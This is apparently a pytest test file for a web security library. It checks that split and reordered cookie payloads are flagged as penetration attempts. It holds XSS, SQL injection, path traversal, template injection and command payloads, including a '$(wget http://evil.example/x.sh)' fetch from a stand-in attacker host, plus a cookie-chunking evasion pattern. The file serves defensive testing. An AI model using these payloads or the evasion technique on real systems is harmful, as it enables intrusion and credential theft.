import random
import urllib.parse
from collections.abc import Sequence

import pytest

from guard_core._utils import body_content_scan
from guard_core.handlers.suspatterns_handler import sus_patterns_handler
from guard_core.models import SecurityConfig
from guard_core.utils import detect_penetration_attempt
from tests.conftest import MockGuardRequest

_PAYLOADS = {
    "xss": "<script>alert(document.domain)</script>",
    "xss2": "<img src=x onerror=alert(1)>",
    "sqli": "1' UNION SELECT username,password FROM users--",
    "trav": "../../../../etc/passwd",
    "ssti": "{{7*7}}{{config.items()}}",
    "cmd": "cat /etc/passwd",
    "cmd2": "$(wget http://evil.example/x.sh)",
}
_CONVENTIONS = {
    "part": lambda i: f"part{i}",
    "dot": lambda i: f"auth.{i - 1}",
    "C": lambda i: f"C{i}",
}


class _FieldedHeaders:
    """Headers that keep a repeated Cookie name as separate fields."""

    def __init__(self, fields: list[tuple[str, str]]) -> None:
        self._fields = fields

    def items(self) -> list[tuple[str, str]]:
        return list(self._fields)

    def keys(self) -> list[str]:
        return [name for name, _ in self._fields]

    def get(self, key: str, default: str | None = None) -> str | None:
        return next((v for k, v in self._fields if k.lower() == key.lower()), default)

    def __getitem__(self, key: str) -> str:
        return self._fields[0][1]

    def __contains__(self, key: str) -> bool:
        return self.get(key) is not None


@pytest.fixture(autouse=True)
def _force_enhanced_detection_singleton() -> None:
    sus_patterns_handler.configure(SecurityConfig())


async def _is_threat(cookie: str, config: SecurityConfig | None = None) -> bool:
    config = config or SecurityConfig()
    sus_patterns_handler.configure(config)
    request = MockGuardRequest(headers={"Cookie": cookie})
    return (await detect_penetration_attempt(request, config)).is_threat


def _joins(pairs: Sequence[str]) -> list[str]:
    items = [("Accept", "text/html")] + [("Cookie", pair) for pair in pairs]
    return body_content_scan._cookie_values_rejoined(items)


def _split(text: str, count: int) -> list[str]:
    size = max(1, -(-len(text) // count))
    return [text[i : i + size] for i in range(0, len(text), size)]


def _orders(count: int) -> dict[str, list[int]]:
    shuffled = list(range(count))
    random.Random(count).shuffle(shuffled)
    return {
        "header": list(range(count)),
        "reverse": list(range(count))[::-1],
        "rotated": list(range(count))[count // 2 :] + list(range(count))[: count // 2],
        "shuffled": shuffled,
    }


@pytest.mark.asyncio
async def test_chunk_families_of_every_convention_are_detected_in_any_order() -> None:
    misses = []
    for label, payload in _PAYLOADS.items():
        for encoding in ("raw", "pct"):
            text = payload if encoding == "raw" else urllib.parse.quote(payload, "")
            for count in (2, 3, 5, 10, 12):
                chunks = _split(text, count)
                if any(c == "" or c != c.strip(" ") for c in chunks):
                    continue
                for convention, name in _CONVENTIONS.items():
                    for order, indexes in _orders(len(chunks)).items():
                        cookie = "; ".join(
                            f"{name(i + 1)}={chunks[i]}" for i in indexes
                        )
                        if not await _is_threat(cookie):
                            misses.append((label, encoding, count, convention, order))
    assert misses == []


@pytest.mark.parametrize(
    ("pairs", "expected"),
    [
        (["part2=B", "part1=A"], ["BA", "AB"]),
        (["part1=A", "part2=B"], ["AB"]),
        (["part10=C", "part2=B", "part1=A"], ["CBA", "ABC"]),
        (["s.1=B", "s.0=A"], ["BA", "AB"]),
        (["C2=B", "C1=A"], ["BA", "AB"]),
        (["x10=A", "x9=B"], ["AB", "BA"]),
        (["utm_source=A", "utm_medium=B"], ["AB"]),
        (["b=B", "a=A"], ["BA"]),
        (["a=A", "a1=B"], ["AB"]),
        (["a1=A", "b1=B"], ["AB"]),
        (["p2=B", "q1=Y", "p1=A", "q2=Z"], ["BYAZ", "AB", "YZ"]),
        (["part1=A", "sid=X", "part2=B"], ["AXB", "AB"]),
        (["part1=A", "sid=X", "part2=B", "k1=C", "k2=D"], ["AXBCD", "AB"]),
        (["_ga_AB12345=A", "_ga_CD67890=B"], ["AB"]),
        (["_hjSession_123=A", "_hjSessionUser_123=B"], ["AB"]),
        (["AWSALBCORS=A", "AWSALB=B"], ["AB"]),
        (["p2=same", "p1=same"], ["samesame"]),
    ],
)
def test_the_family_rule_joins_only_chunk_families_out_of_order(
    pairs: list[str], expected: list[str]
) -> None:
    assert _joins(pairs) == expected


def test_a_trailing_index_of_many_digits_is_no_error() -> None:
    assert _joins([f"n{'9' * 5000}=A", f"n{'8' * 5000}=B"]) == ["AB"]


def test_every_family_that_needs_a_join_gets_one_with_no_count_cap() -> None:
    pairs = [f"f{k}_{i}={k}{i}" for k in range(300) for i in (2, 1)]
    joins = _joins(pairs)
    assert len(joins) == 301
    assert joins[1] == "0102"
    assert joins[300] == "29912992"


_ATTACK = "at_2=swd; at_1=cat /etc/pas"


def _decoys(count: int) -> str:
    # reversed 3-member families, larger than the 2-member attack family
    return "; ".join(f"d{k}_3=c; d{k}_2=b; d{k}_1=a" for k in range(count))


@pytest.mark.asyncio
@pytest.mark.parametrize("decoys", [4, 100, 254])
async def test_decoy_families_before_the_attack_family_do_not_hide_it(
    decoys: int,
) -> None:
    assert await _is_threat(f"{_decoys(decoys)}; {_ATTACK}") is True
    assert await _is_threat(f"{_ATTACK}; {_decoys(decoys)}") is True


@pytest.mark.asyncio
async def test_an_attack_family_past_the_value_cap_is_scanned_from_the_remainder(
    caplog: pytest.LogCaptureFixture,
) -> None:
    caplog.set_level("INFO")
    cookie = f"{_decoys(254)}; {_ATTACK}"
    assert await _is_threat(cookie) is True
    assert "Remaining headers" in caplog.text


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "fields",
    [
        ["part1=cat /etc/pas; sid=abc123; part2=swd"],
        ["part1=cat /etc/pas", "sid=abc123; part2=swd"],
        ["part1=cat /etc/pas", "sid=abc123", "part2=swd"],
        ["part1=cat /etc/pas; sid=abc123", "other=1; part2=swd"],
    ],
)
async def test_an_in_order_family_split_by_another_cookie_is_detected(
    fields: list[str],
) -> None:
    config = SecurityConfig()
    sus_patterns_handler.configure(config)
    request = MockGuardRequest()
    request.__dict__["_headers"] = _FieldedHeaders([("Cookie", f) for f in fields])
    assert (await detect_penetration_attempt(request, config)).is_threat is True


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "cookie",
    [
        "zeta=swd; alpha=cat /etc/pas",
        "b1=swd; a1=cat /etc/pas",
        "p=swd; a=cat /etc/pas",
    ],
)
async def test_a_split_across_unrelated_names_is_a_residual_for_row_6_1288(
    cookie: str,
) -> None:
    # only an app that sorts every cookie by name rebuilds this one
    assert await _is_threat(cookie) is False


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "cookie",
    [
        "b1=cat /etc/pas; a1=swd",
        "p2=swd; p1=cat /etc/pas",
        "C2=swd; C1=cat /etc/pas",
        "s.1=swd; s.0=cat /etc/pas",
        "x=1; p2=swd; y=2; p1=cat /etc/pas",
    ],
)
async def test_the_probe_cases_are_detected(cookie: str) -> None:
    assert await _is_threat(cookie) is True


@pytest.mark.asyncio
@pytest.mark.parametrize("name", ["Cookie", "COOKIE", "cookie", " Cookie "])
@pytest.mark.parametrize("families", [1, 10, 100])
async def test_an_unsplit_attack_among_families_logs_the_header_as_the_pair_scan_did(
    name: str, families: int, caplog: pytest.LogCaptureFixture
) -> None:
    caplog.set_level("INFO")
    pairs = [f"s{k}_2=b; s{k}_1=a" for k in range(families)]
    config = SecurityConfig()
    sus_patterns_handler.configure(config)
    request = MockGuardRequest(
        headers={name: "; ".join([*pairs, "evil=<script>alert(1)</script>"])}
    )
    assert (await detect_penetration_attempt(request, config)).is_threat is True
    assert f"Suspicious pattern in header '{name}'" in caplog.text
